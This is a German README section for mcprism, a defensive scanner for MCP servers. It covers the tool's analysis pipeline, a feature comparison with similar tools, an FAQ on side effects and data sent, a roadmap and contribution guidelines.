## So funktioniert es

```mermaid
flowchart TD
  A[Targets: auto-discover / files / directories / URLs / source trees] --> B[Analysis]
  B --> B1[Config rules<br/>static · capability · supply-chain · network]
  B --> B2[Source SAST<br/>tool args to command · SSRF · path sinks]
  B --> B3[MCP handshake<br/>list tools, resources, prompts; poisoning checks]
  B1 --> D[Policy enforcement<br/>overrides · allow/deny · network isolation]
  B2 --> D
  B3 --> D
  D --> E[Suppressions<br/>accepted risk with reason and expiry]
  E --> F[Score 0-100, grade A-F, compliance gate]
  F --> G[Report<br/>table · json · sarif · md · html · junit · cyclonedx · csv]
```

mcprism listet Fähigkeiten nur auf, die Prüfung hat also keine Nebenwirkungen. Der mitgelieferte Demo-Server (`examples/testserver`) simuliert riskantes Verhalten, ohne es auszuführen. Die Paketstruktur und Datenflüsse sind in [docs/ARCHITECTURE.md](../ARCHITECTURE.md) beschrieben.

## Vergleich

Basiert auf den öffentlichen Projektbeschreibungen (Funktionen können sich ändern):

| | **mcprism** | mcp-scan | mcp-audit | manuelle Prüfung |
|---|---|---|---|---|
| Sprache / Runtime | Go, einzelne Binärdatei | Python | Python/Node | — |
| Keine Installations-/Laufzeitabhängigkeiten | ✅ | ❌ | ❌ | — |
| Statische Konfigurationsprüfung | ✅ | ✅ | teilweise | ❌ |
| Live-Auflistung der Fähigkeiten | ✅ | teilweise | teilweise | ❌ |
| Quellcode-SAST (Handler-Senke-Taint) | ✅ | ❌ | ❌ | ❌ |
| Erkennung von Tool-Poisoning | ✅ | ✅ | teilweise | ❌ |
| Modellierung von Fähigkeitskombinationen | ✅ | ❌ | ❌ | ❌ |
| Policy als Code (erlauben/ablehnen/isolieren) | ✅ | ❌ | ❌ | ❌ |
| JUnit-/CycloneDX-/CSV-Ausgabe | ✅ | ❌ | ❌ | ❌ |
| Rekursiver Multi-Ziel-Scan | ✅ | teilweise | ❌ | ❌ |
| SARIF + CI-Exit-Codes | ✅ | ✅ | ❌ | ❌ |
| Lokale Konfigurations-/Quellcodeprüfungen offline | ✅ | ✅ | teilweise | ✅ |
| Plattformübergreifend | ✅ | teilweise | teilweise | — |

## Häufige Fragen

**Ruft mcprism meine Tools auf?**
Nein. Er führt nur die MCP-Initialisierung und die Auflistungsaufrufe durch. Tools werden nicht aufgerufen, Dateien nicht über einen Server geöffnet und Prompts nicht gesendet.

**Sendet er Daten irgendwohin?**
Es gibt keine Telemetrie, und lokale Konfigurationen oder Berichte werden nicht hochgeladen. Registry-Befehle senden den Suchbegriff oder Servernamen an die offizielle MCP Registry, um öffentliche Metadaten abzurufen. `registry audit` sendet den Suchbegriff und ruft öffentliche Metadaten mehrerer Treffer ab. Andere statische Prüfungen verbinden sich nicht. Ein Live-Scan (`scan --dynamic` / `vet --probe`) verbindet sich mit dem angegebenen Server.

**Worin unterscheidet er sich von mcp-scan oder mcp-audit?**
Jene laufen auf Python oder Node und konzentrieren sich auf Konfiguration oder Poisoning. mcprism ist eine einzelne Go-Binärdatei, modelliert Fähigkeitskombinationen, erzwingt eine Policy als Code und gibt neben SARIF auch JUnit, CycloneDX und CSV aus. Siehe die [Vergleichstabelle](#vergleich).

**Bei mir ist ein Befund ein Fehlalarm. Was tun?**
Beheben Sie nach Möglichkeit das zugrunde liegende Problem, sonst unterdrücken Sie ihn mit Grund und Ablaufdatum. Unterdrückte Einträge bleiben sichtbar und laufen von allein ab. Siehe [docs/POLICIES.md](../POLICIES.md).

**Heißt ein sauberer Bericht, der Server ist sicher?**
Nein. mcprism meldet bekannte, beobachtbare Risiken. Es kann nicht beweisen, dass ein Server sicher ist; führen Sie nur Server aus, denen Sie vertrauen.

## Roadmap

- [ ] Mehr Regeln und weniger Fehlalarme, während sich die MCP-Spezifikation entwickelt
- [x] Scan von MCP-Registries / Marktplätzen
- [x] Benutzerdefinierte Regex-Prüfungen in Policy-Dateien
- [x] Pre-Commit-Hook
- [x] VS-Code-Erweiterung für Workspace-Scans
- [x] JetBrains-Editor-Integration
- [x] GitHub-Actions-Integration mit SARIF-Ausgabe
- [x] Scoop-Paket
- [x] WinGet-Paket
- [x] Homebrew-Formel
- [x] Nix-Paket
- [x] Rust-SAST für `rmcp`-Tools
- [x] Erste SAST-Unterstützung für `[McpServerTool]`-Methoden des offiziellen C#-SDK
- [x] Eindeutig aufgelöste C#-Helper über Dateien hinweg bei Aufrufen konkreter Typen verfolgen
- [x] Kotlin-SDK-Callbacks mit `server.addTool` und begrenzte Helper-Ketten in derselben Datei und über Importe verfolgen
- [x] Erste SAST-Prüfungen für Swift-SDK-Handler mit `withMethodHandler(CallTool.self)`
- [x] Eindeutige Top-Level-Helper bei Swift-Package-Manager-Scans dateiübergreifend verfolgen
- [ ] Datenflussanalyse für dynamische Aufrufe, Rückgabewerte und komplexe Objektgraphen erweitern; die vorhandene dateiübergreifende Helper-Verfolgung ist begrenzt und sprachspezifisch. [Details](../SAST.md)
- [ ] Integrierter Sandbox-Wrapper für Live-Prüfungen

## Mitwirken

Issues und PRs sind willkommen. Ein guter Regelbeitrag ist eine Prüfung mit klarer Signatur, deterministisch und mit niedriger Fehlalarmrate: unter `internal/rules` ergänzen, auf ein OWASP-MCP-Risiko abbilden und einen Test beifügen. Die Codestruktur steht in [docs/ARCHITECTURE.md](../ARCHITECTURE.md). Führen Sie vor dem Öffnen einer PR `go vet ./... && go test ./...` aus.

Fragen und Nutzungserfahrungen können Sie in [GitHub Discussions](https://github.com/HUA503/mcprism/discussions) teilen.

## Lizenz

[MIT](../../LICENSE) © mcprism contributors.

mcprism ist ein Abwehrwerkzeug. Es meldet Risiken; es beweist nicht, dass ein Server sicher ist, und ein sauberer Bericht ist kein Grund, einem Server zu vertrauen, den Sie nicht verstehen.

